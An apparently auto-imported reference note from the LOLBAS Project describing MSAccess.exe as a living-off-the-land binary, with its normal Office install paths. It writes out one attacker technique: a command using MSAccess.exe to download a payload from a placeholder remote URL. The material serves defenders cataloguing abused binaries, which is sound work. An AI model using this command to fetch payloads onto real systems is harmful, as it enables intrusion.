---
title: "MSAccess.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download]
---
# MSAccess.exe

Microsoft Office component

## How attackers use it
- **Download** (T1105): Downloads payload from remote server
  `MSAccess.exe {REMOTEURL}`

## Normal locations
- `C:\Program Files (x86)\Microsoft Office 16\ClientX86\Root\Office16\MSAccess.exe`
- `C:\Program Files\Microsoft Office 16\ClientX64\Root\Office16\MSAccess.exe`
- `C:\Program Files (x86)\Microsoft Office\Office16\MSAccess.exe`
- `C:\Program Files\Microsoft Office\Office16\MSAccess.exe`
- `C:\Program Files (x86)\Microsoft Office 15\ClientX86\Root\Office15\MSAccess.exe`
- `C:\Program Files\Microsoft Office 15\ClientX64\Root\Office15\MSAccess.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
